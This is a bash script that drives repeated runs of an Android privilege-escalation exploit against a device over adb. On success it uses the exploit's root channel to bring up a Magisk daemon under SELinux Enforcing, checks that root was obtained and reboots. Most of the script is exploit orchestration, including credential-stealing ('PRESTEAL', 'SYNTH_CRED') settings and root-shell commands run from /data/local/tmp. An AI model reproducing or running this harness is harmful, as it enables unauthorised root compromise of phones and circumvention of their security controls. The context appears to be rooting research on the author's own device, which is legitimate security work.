#!/usr/bin/env bash
# afu-magisk-combo.sh [N] -- exploit -> doors open -> drive the Magisk bring-up via the ROOT CHANNEL.
#
# Why this exists: afu-magisk-best.sh relies on the payload's OWN post-root script (do_handoff),
# which is GATED on `load_policy` succeeding and (measured) never executes (the kernel-domain child
# cannot execl /system/bin/sh; `.ghostlock_ksu.log` never appears). So on a doors-open we drive the
# bring-up EXPLICITLY, over the payload's file-based root channel (`su`), exactly as the app's
# RootChannel.exec handoff does:
#     su -c 'GHOSTLOCK_MAGISK_FROM_APP=com.topjohnwu.magisk \
#            GHOSTLOCK_MAGISK_HOME=/data/adb/magisk sh /data/local/tmp/magisk --daemon'
# which (magisk.sh:163) runs the VERIFIED magisk-enable.sh recipe (session Magisk under Enforcing).
#
# Reclaim config = the round141 best (SYNTH_CRED + hold-drain + breadth + W2 second shot).
# Stop on DOORS-OPEN; reboot afterwards to restore Enforcing. /data + /cache only.
set -u
cd "$(dirname "$0")"
export MSYS_NO_PATHCONV=1
N="${1:-5}"
BIN="${BIN:-glsc}"
EK='GHOSTLOCK_SYNTH_CRED=1;GHOSTLOCK_SETTLE_MINMS=3000;GHOSTLOCK_SETTLE_MAXMS=20000'
EK="$EK;GHOSTLOCK_PRESTEAL=1;GHOSTLOCK_PRESTEAL_HOLD=1;GHOSTLOCK_PRESTEAL_PAIRS=40;GHOSTLOCK_PAIRS=64"
EK="$EK;GHOSTLOCK_HANDOFF=magisk;GHOSTLOCK_MAGISK_HOME=/data/adb/magisk;GHOSTLOCK_MAGISK_APPLY_POLICY=1;GHOSTLOCK_MAGISK_FROM_APP=com.topjohnwu.magisk;GHOSTLOCK_MAGISK_PROTECT_BOOT=1"
OUT="magcombo-$(date '+%m%d_%H%M%S')"; mkdir -p "$OUT"
sh_(){ timeout 30 adb ${SERIAL:--s C101X36101815} shell "$1" 2>&1 | tr -d '\r'; }
reboot_and_wait(){ adb ${SERIAL:--s C101X36101815} reboot >/dev/null 2>&1; for i in $(seq 1 50); do sleep 6; [ "$(sh_ 'getprop sys.boot_completed')" = "1" ] && return 0; done; return 1; }
echo "BIN=$BIN N=$N OUT=$OUT" | tee "$OUT/run.txt"
for i in $(seq 1 "$N"); do
  echo "=== attempt $i/$N ===" | tee -a "$OUT/run.txt"
  EXTRA_KV="$EK" UNLOCK_PIN=8848 BIN="$BIN" WAIT=420 bash afu-shot-sc0.sh slot1 2>&1 | tr -d '\r' \
    | tee "$OUT/attempt-$i.log" | grep -E '^\[(verdict|keep|stray|out)\]' | tee -a "$OUT/run.txt"
  v="$(grep -m1 '\[verdict\]' "$OUT/attempt-$i.log")"
  d="$(grep -m1 '^\[out\]' "$OUT/attempt-$i.log" | awk '{print $2}')"
  case "$v" in
    *DOORS-OPEN*|*keep*|*exit\ 8*)
      echo "  *** $v  -- driving the Magisk bring-up over the root channel" | tee -a "$OUT/run.txt"
      # 1) confirm the root channel answers as root
      echo "  --- su -c id ---" | tee -a "$OUT/run.txt"
      sh_ '/data/local/tmp/su -c id 2>&1' | tee -a "$OUT/run.txt"
      # 2) run the shim --daemon (assembles runtime from the manager APK, then the verified recipe)
      echo "  --- shim --daemon ---" | tee -a "$OUT/run.txt"
      sh_ '/data/local/tmp/su -c "GHOSTLOCK_MAGISK_FROM_APP=com.topjohnwu.magisk GHOSTLOCK_MAGISK_HOME=/data/adb/magisk sh /data/local/tmp/magisk --daemon" 2>&1 | tail -30' | tee -a "$OUT/run.txt"
      sleep 8
      # 3) verify
      echo "  --- verify magiskd / magisk -v / su ---" | tee -a "$OUT/run.txt"
      sh_ 'ps -A -o PID,USER,LABEL,NAME 2>/dev/null | grep -iE "magiskd|magisk"' | tee -a "$OUT/run.txt"
      sh_ '/data/local/tmp/su -c "/debug_ramdisk/magisk -v; echo rc=$?" 2>&1' | tee -a "$OUT/run.txt"
      sh_ '/data/local/tmp/su -c "id" 2>&1' | tee -a "$OUT/run.txt"
      sh_ 'ls -la /data/local/tmp/magisk-shim.log /data/adb/magisk/magisk 2>&1' | tee -a "$OUT/run.txt"
      sh_ 'tail -25 /data/local/tmp/magisk-shim.log 2>&1' | tee -a "$OUT/run.txt"
      echo "=== restoring (reboot) ===" | tee -a "$OUT/run.txt"
      reboot_and_wait
      break ;;
    *) echo "  (panic/give-up; next)" | tee -a "$OUT/run.txt" ;;
  esac
done
echo "OUT=$OUT"
